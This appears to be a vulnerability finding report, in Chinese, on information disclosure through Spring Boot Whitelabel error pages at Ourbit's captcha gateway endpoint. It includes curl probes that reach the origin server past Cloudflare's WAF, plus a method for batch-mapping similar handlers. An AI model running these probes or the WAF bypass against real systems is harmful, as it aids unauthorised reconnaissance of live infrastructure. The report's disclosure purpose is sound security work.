# Ourbit /ucgateway/captcha_api/captcha/config —— 白名单端点匿名暴露 Spring Boot Whitelabel 错误页
（finding_id=3841 / task#235；2026-11-13 09:49–09:56 GMT，curl 8.18.0，零凭据，串行 ≥0.95s）

## 0. 前置条件
- 零账号 / 零 Cookie / 零 Token
- **curl 必须 `--noproxy '*'`**：该 vhost 对平台 mitmproxy 出口 TLS 断连（走代理 = 全假阴性）
- 打源站需 `--resolve www.ourbit.io:443:<ORIGIN_IP>`（本环境实测 143.204.181.100）；CF 通道对含 actuator/captcha 关键字的请求可能返回 403 WAF 页
- 只读 + 只发空 body 的写方法，串行 ≥0.95s

## 1. 主判据 A：405 Whitelabel（allow 方法表 + 服务器时区）

```bash
curl -sS --noproxy '*' --resolve www.ourbit.io:443:<ORIGIN_IP> \
  -X POST 'https://www.ourbit.io/ucgateway/captcha_api/captcha/config?action=get' \
  -H 'Accept: text/html' -H 'Content-Type: application/json' -d '{}' -D -
```

实测回显（源站 openresty，284B）：

```
HTTP/2 405
allow: GET
content-language: en
content-type: text/html;charset=UTF-8
server: openresty
access-control-allow-credentials: true
access-control-allow-headers: ACCEPT, CONTENT-TYPE, X-OURBIT-SIGN, X-OURBIT-NONCE, LANGUAGE, VERSION,
  trochilus-trace-id, trochilus-uid, Authorization, NONCE, Uid, origin, timezone, device-id, platform,
  is-app, SIGNATURE, REQUEST-TIME, RECV-WINDOW, Pragma, Ucenter-Token, Ucenter-Via, x-web-sign,
  user-agent, timezone-login, captcha-token, luminex-trace-id, luminex-uid

<html><body><h1>Whitelabel Error Page</h1><p>This application has no explicit mapping for /error,
so you are seeing this as a fallback.</p><div id='created'>Fri Nov 13 17:49:36 CST 2026</div>
<div>There was an unexpected error (type=Method Not Allowed, status=405).</div></body></html>
```

判据：
1. `Whitelabel Error Page` ⇒ 后端 Spring Boot，且 `/error` 走默认兜底（未自定义 ErrorController）
2. `allow: GET` ⇒ 该白名单 handler 真实存在，且只注册了 GET
3. `created` 为 CST：客户端同刻 09:49 GMT → 服务端 17:49 CST，直接推出服务器时区 = UTC+8 / Asia-Shanghai
4. `access-control-allow-headers` 全量回显 ⇒ 网关 CORS 白名单，含内部头名（trochilus-uid / luminex-uid / Ucenter-Via / SIGNATURE / RECV-WINDOW / timezone-login 等），对后续构造「看起来合法」的请求有指向价值

## 2. 主判据 B：500 Whitelabel（缺 action 参数）

```bash
curl -sS --noproxy '*' --resolve www.ourbit.io:443:<ORIGIN_IP> \
  'https://www.ourbit.io/ucgateway/captcha_api/captcha/config' -H 'Accept: text/html' -D -
```

实测：HTTP/2 500，287B，同模板，`created: Fri Nov 13 17:49:56 CST 2026`，`type=Internal Server Error, status=500`。说明参数绑定异常同样落默认错误页，时区可重复获取。

## 3. 内容协商对照（关键：证明是应用层而非网关兜底）

同一 URL，只把 `Accept` 换成 `application/json`：

```bash
curl -sS --noproxy '*' --resolve www.ourbit.io:443:<ORIGIN_IP> \
  'https://www.ourbit.io/ucgateway/captcha_api/captcha/config' -H 'Accept: application/json'
```

实测：`200 | 81B | {"code":33333,"msg":"config.action: must not be blank"}`

⇒ HTML 分支落 Spring 默认错误页、JSON 分支落业务 handler，二者并存即证明错误页是 Spring 应用层输出，不是网关统一页。

## 4. CF 通道差异

同构请求（PUT/DELETE/PATCH）走默认 DNS（不经 --resolve）→ `405 | 1398B | server: cloudflare`，Whitelabel 页被 CF 注入 `window.__CF$cv$params` challenge script。用 `server` 头 + 响应体积（284/287B vs 1398B）即可区分源站原版与 CF 注入版。

## 5. 阴性对照（界定影响面）

- 去掉 `?action=get` → 405/500 消失（转 200|81B 业务码），说明是白名单 handler 自身的方法/参数绑定异常
- 非白名单路径：`GET /ucgateway/captcha_api/actuator/env`（Accept: application/json）→ `200 | 86B | server: openresty | {"code":401,"msg":"UNAUTHORIZED","data":null,...}`，无 Whitelabel 页
  ⇒ 网关前置 401 仍生效，该泄露仅存在于白名单 handler 面

## 6. 影响边界（不夸大）

已成立：框架世代（Spring Boot + Whitelabel 默认错误页）、服务器时区 CST(=UTC+8/Asia-Shanghai)、逐路径 allow 方法表、网关 CORS 允许头全清单。

未成立：未泄露堆栈 / 类名 / 包名 / 配置值（`trace=true` / `message=true` 不改变输出，仍为 287B 精简版）；不构成认证绕过；未取得任何业务数据或凭据。

## 7. 平移到同类端点的一行化探测

对网关白名单前缀下的候选路径逐个做「GET 无参 + POST 空 JSON + Accept: text/html」，出现 284/287B 的 Whitelabel 模板即命中；顺带记录 `allow` 头与 `created` 时区，可低成本批量测绘 Spring Boot 白名单 handler 面。

## 8. 常见失败原因

- 走代理 → TLS 断连 / 000 → 全假阴性：务必 `--noproxy '*'`
- 不带 `Accept: text/html` → 落 JSON 业务分支，看不到 Whitelabel 页
- 只发 GET、不制造 405/500 → 走正常业务码，不会触发错误页
- 直打 CF 默认通道且路径含 actuator/captcha → 可能被 403 WAF 拦或被替换成 1398B challenge 页，需 `--resolve` 源站